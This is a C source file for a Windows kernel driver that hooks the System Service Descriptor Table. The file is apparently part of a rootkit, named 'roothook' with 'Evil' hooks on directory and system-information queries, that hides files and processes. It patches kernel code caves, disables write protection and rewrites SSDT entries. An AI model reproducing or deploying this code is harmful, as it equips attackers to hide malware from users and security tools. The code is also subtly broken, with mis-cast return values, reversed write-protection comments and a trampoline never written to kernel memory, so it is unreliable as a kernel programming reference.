#include "SSDT.h"

PKSERVICE_DESCRIPTOR_TABLE KiServiceDescriptorTable = NULL;
PVOID KernelImageBaseAddress = NULL;
BYTE* KernelTextSection = NULL;
ULONG TextSectionSize = 0;
PVOID ActualNtQueryDirFile = NULL;
PVOID ActualNtQueryDirFileEx = NULL;
PVOID ActualNtQuerySystemInformation = NULL;
PVOID ActualNtQueryInformationByName = NULL;



 NTSTATUS GetSsdtBase(_Out_ PULONG64 SdtBase) {
	ULONG64 kernelBase;
	if (GetKernelBase(NULL, (PVOID)&kernelBase) != STATUS_SUCCESS) {
		DbgPrint("[-] couldn't resolve kernel base address\n");
		return STATUS_NOT_FOUND;
	}
	*SdtBase = (ULONG64)kernelBase + SERVICE_DESCRIPTOR_TABLE_RVA;
	return STATUS_SUCCESS;
}

 NTSTATUS GetSsdtsBase(_Out_ PULONG64 SdtsBase) {
	ULONG64 kernelBase;
	if (GetKernelBase(NULL, (PVOID)&kernelBase) != STATUS_SUCCESS) {
		DbgPrint("[-] couldn't resolve kernel base address\n");
		return STATUS_NOT_FOUND;
	}
	*SdtsBase = (ULONG64)kernelBase + SERVICE_DESCRIPTOR_TABLE_SHADOW_RVA;
	return STATUS_SUCCESS;
}



NTSTATUS GetSSDTFunctionAddress(_In_ ULONG index, _In_ PKSERVICE_DESCRIPTOR_TABLE SdtBase, _Out_ PULONG64 functionAddress){
    
	if (!SdtBase || index < 1)
        return STATUS_NOT_FOUND;

    PULONG32 ServiceTable = SdtBase->ServiceTableBase;
    DWORD relative = ServiceTable[index -1];
    relative >>= 4;

    *functionAddress = (ULONG64)ServiceTable + (ULONG64)relative;
	return STATUS_SUCCESS;
}







NTSTATUS ConvertForServiceTable(_In_ ULONG64 SdtBase, _In_ ULONG64 kernelOffset , _Out_ PDWORD TableNewOffset)
{
    if (!SdtBase || !kernelOffset)
        return STATUS_INVALID_PARAMETER;

    ULONG64 newOffset = ((ULONG64)kernelOffset - (ULONG64)SdtBase);
    *TableNewOffset = (DWORD)(newOffset << 4); // Store as << 4 (reverse of sar 4)
 
    return STATUS_SUCCESS;
}





NTSTATUS InitializeSSDTHook() {
	
	NTSTATUS Status = STATUS_SUCCESS;

	KiServiceDescriptorTable = (PKSERVICE_DESCRIPTOR_TABLE)GetSsdtBase(&(ULONG64)KiServiceDescriptorTable);
	if (KiServiceDescriptorTable == NULL) {
		DbgPrintEx(0, 0, "driver SSDT hook failed (cannot find the service descriptor table)\n");
		return STATUS_NOT_FOUND;
	}
	Status = GetKernelBase(NULL , KernelImageBaseAddress);
	if (Status != STATUS_SUCCESS) {
		DbgPrintEx(0, 0, "driver SSDT hook failed (cannot find the base address of the kernel image)\n");
		return STATUS_NOT_FOUND;
	}
	KernelTextSection = (BYTE*)GetTextSectionOfSystemModule(KernelImageBaseAddress, &TextSectionSize);
	if (KernelTextSection == NULL || TextSectionSize == 0) {
		DbgPrintEx(0, 0, "driver SSDT hook failed (cannot find the base address / size of the .text section of the kernel)\n");
		return STATUS_NOT_FOUND;
	}


	//// Perform hooks for NtQueryDirectoryFile/Ex + NtQuerySystemInformation if not DKOM:
	//Status = roothook::SSDT::SystemServiceDTHook(&roothook::EvilQueryDirectoryFileEx, NTQUERYEX_TAG);
	//if (!NT_SUCCESS(Status)) {
	//	return Status;
	//}
	//Status = roothook::SSDT::SystemServiceDTHook(&roothook::EvilQueryDirectoryFile, NTQUERY_TAG);
	//if (!NT_SUCCESS(Status)) {
	//	return Status;
	//}
	//if (!IS_DKOM) {
	//	Status = roothook::SSDT::SystemServiceDTHook(&roothook::EvilQuerySystemInformation, NTQUERYSYSINFO_TAG);
	//	if (!NT_SUCCESS(Status)) {
	//		return Status;
	//	}
	//}
	return STATUS_SUCCESS;
}












NTSTATUS SystemServiceDTHook(PVOID HookingFunction, ULONG Tag) {
	/*
	Business logic of hook:
	1) Get address of ServiceDescriptorTable with specific pattern matching in the kernel code section (.text)
	2) Get the address of the current function (will be put in *OriginalFunction) from the SSDT
	3) Add the address of the hooking function to the data of the trampoline dummy (SSDT entry is only 32 bits in x64, need to create stub hook and kump to that)
	4) Find an area inside the kernel's code section (.text) that can hold the data of the trampoline dummy hook (check sequence of nops big enough)
	5) Map the kernel's image into writeable memory, change protection settings to be able to write dummy hook into the kernel, write it into the kernel
	6) Disable WP (Write-Protected), patch the SSDT entry, enable WP protections
	7) Unmap the kernel image to save changes
	*/
	BYTE DummyTrampoline[] = { 0x50,  // push rax
							   0x48, 0xb8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // movabs rax, HookingFunction
							   0x48, 0x87, 0x04, 0x24,  // xchg QWORD PTR [rsp],rax
							   0xc3 };  // ret (jmp to HookingFunction)

	PVOID TrampolineSection = NULL;  // Will hold the matching sequence of nop/int3 instructions for the trampoline hook
	PVOID KernelMapping = NULL;
	PVOID* OriginalFunction = NULL;
	PMDL KernelModuleDescriptor = NULL;
	//KIRQL CurrentIRQL = NULL;
	ULONG SyscallNumber = 0;
	DWORD SSDTEntryValue = 0;
	NTSTATUS Status = STATUS_UNSUCCESSFUL;
	PULONG KiServiceTableBase = NULL;


	// Check for invalid parameters:
	if (HookingFunction == NULL || Tag == 0) {  
		DbgPrintEx(0, 0, "driver SSDT hook failed (invalid parameters: %p, %lu)\n", HookingFunction, Tag);
		return STATUS_INVALID_PARAMETER;
	}


	// Get the original function matching buffer and find the syscall number:
	switch (Tag) {
	case NTQUERY_TAG:
		OriginalFunction = &ActualNtQueryDirFile;
		SyscallNumber = NTQUERY_SYSCALL;
		break;
	case NTQUERYEX_TAG: 
		OriginalFunction = &ActualNtQueryDirFileEx;
		SyscallNumber = NTQUERYEX_SYSCALL;
		break;
	case NTQUERYSYSINFO_TAG:
		OriginalFunction = &ActualNtQuerySystemInformation; 
		SyscallNumber = NTQUERYSYSINFO_SYSCALL;
		break;
	default:
		DbgPrintEx(0, 0, "driver SSDT hook failed (invalid tag: %lu)\n", Tag);
		return STATUS_INVALID_PARAMETER;
	}


	// Get the address of the original function from the SSDT and copy the new function (HookingFunction) to the trampoline hook:
	Status = GetSSDTFunctionAddress(SyscallNumber,KiServiceDescriptorTable, *OriginalFunction);
	if (Status != STATUS_SUCCESS)
		return Status;
	RtlCopyMemory(&DummyTrampoline[3], &HookingFunction, sizeof(PVOID));
	DbgPrintEx(0, 0, "driver SSDT hook, actual syscall function (%lu) - %p\n", SyscallNumber, *OriginalFunction);


	// Find a long enough sequence of nop/int3 instructions in the kernel's .text section to put the trampoline hook in:
	TrampolineSection = FindUnusedMemory(KernelTextSection, TextSectionSize, sizeof(DummyTrampoline));
	if (TrampolineSection == NULL) {
		
		DbgPrintEx(0, 0, "driver SSDT hook %lu failed (cannot find sequence of %zu bytes that are nop/int3 instructions, %p, %lu)\n", SyscallNumber, sizeof(DummyTrampoline), KernelTextSection, TextSectionSize);
		*OriginalFunction = NULL;
		return STATUS_NOT_FOUND;
	}
	DbgPrintEx(0, 0, "driver SSDT hook, found code cave at %p (%lu)\n", TrampolineSection, SyscallNumber);


	// Map the kernel into writeable space to be able to put trampoline hook in and modify the SSDT entry:
	KernelModuleDescriptor = IoAllocateMdl(TrampolineSection, sizeof(DummyTrampoline), 0, 0, NULL);
	if (KernelModuleDescriptor == NULL) {
		DbgPrintEx(0, 0, "driver SSDT hook %lu failed (cannot allocate module descriptor to write into the kernel image, %p, %zu)\n", SyscallNumber, TrampolineSection, sizeof(DummyTrampoline));
		*OriginalFunction = NULL;
		return STATUS_MEMORY_NOT_ALLOCATED;
	}
	DbgPrintEx(0, 0, "driver SSDT hook, module descriptor at %p (%lu)\n", KernelModuleDescriptor, SyscallNumber);
	MmProbeAndLockPages(KernelModuleDescriptor, KernelMode, IoReadAccess);
	DbgPrintEx(0, 0, "driver SSDT hook, locked pages (%lu)\n", SyscallNumber);
	KernelMapping = MmMapLockedPagesSpecifyCache(KernelModuleDescriptor, KernelMode, MmCached, NULL, FALSE, NormalPagePriority);
	if (KernelMapping == NULL) {
		MmUnlockPages(KernelModuleDescriptor);
		IoFreeMdl(KernelModuleDescriptor);
		DbgPrintEx(0, 0, "\n\n-=-=-=-=-=HOOK hook %lu failed (cannot map the kernel into writeable memory)\n", SyscallNumber);
		DbgPrintEx(0, 0, "\n-=-=-=-=-=HOOK ENDED=-=-=-=-=-\n\n");
		*OriginalFunction = NULL;
		return STATUS_UNSUCCESSFUL;
	}
	DbgPrintEx(0, 0, "driver SSDT hook, mapped module to %p (%lu)\n", KernelMapping, SyscallNumber);


	// Set the protection settings of the memory range to be both writeable and readable:
	Status = MmProtectMdlSystemAddress(KernelModuleDescriptor, PAGE_READWRITE);
	if (!NT_SUCCESS(Status)) {
		MmUnmapLockedPages(KernelMapping, KernelModuleDescriptor);
		MmUnlockPages(KernelModuleDescriptor);
		IoFreeMdl(KernelModuleDescriptor);
		DbgPrintEx(0, 0, "\n\n-=-=-=-=-=HOOK LOG=-=-=-=-=-\n\n");
		DbgPrintEx(0, 0, "driver SSDT hook %lu failed (cannot change protection settings to RW)\n", SyscallNumber);
		DbgPrintEx(0, 0, "\n-=-=-=-=-=HOOK ENDED=-=-=-=-=-\n\n");
		*OriginalFunction = NULL;
		return STATUS_UNSUCCESSFUL;
	}


	// Patch the SSDT entry and write trampoline hook into the kernel:
	KiServiceTableBase = (PULONG)KiServiceDescriptorTable->ServiceTableBase;
	EnableWP();  // Disable WP (Write-Protection) to be able to write into the SSDT
	*(PVOID*)&DummyTrampoline[3] = HookingFunction;// Copy the trampoline hook in the kernel's memory
	Status = ConvertForServiceTable((ULONG64)KiServiceDescriptorTable, (ULONG64)TrampolineSection, &SSDTEntryValue);
	if (Status != STATUS_SUCCESS) {
		DbgPrintEx(0, 0, "driver SSDT hook %lu failed (cannot change Convert Trampoline offset to one fits to service table)\n", SyscallNumber);

		return Status;
	}
	SSDTEntryValue &= 0xFFFFFFF0;
	SSDTEntryValue += KiServiceTableBase[SyscallNumber] & 0x0F;
	KiServiceTableBase[SyscallNumber] = SSDTEntryValue;
	DisableWP();  // Enable WP (Write-Protection) to restore earlier settings


	// Unmap the kernel image:
	MmUnmapLockedPages(KernelMapping, KernelModuleDescriptor);
	MmUnlockPages(KernelModuleDescriptor);
	IoFreeMdl(KernelModuleDescriptor);


	// Make sure the hook worked:
	Status = GetSSDTFunctionAddress(SyscallNumber, KiServiceDescriptorTable, *OriginalFunction);
	if (Status != STATUS_SUCCESS) {
		DbgPrintEx(0, 0, "driver SSDT hook %lu failed, original function = entry value = %p\n", SyscallNumber, *OriginalFunction);
		return Status;

	}
	DbgPrintEx(0, 0, "[+] driver SSDT hook %lu succeeded, original = %p\n",	SyscallNumber, *OriginalFunction);
	
	return STATUS_SUCCESS;
}


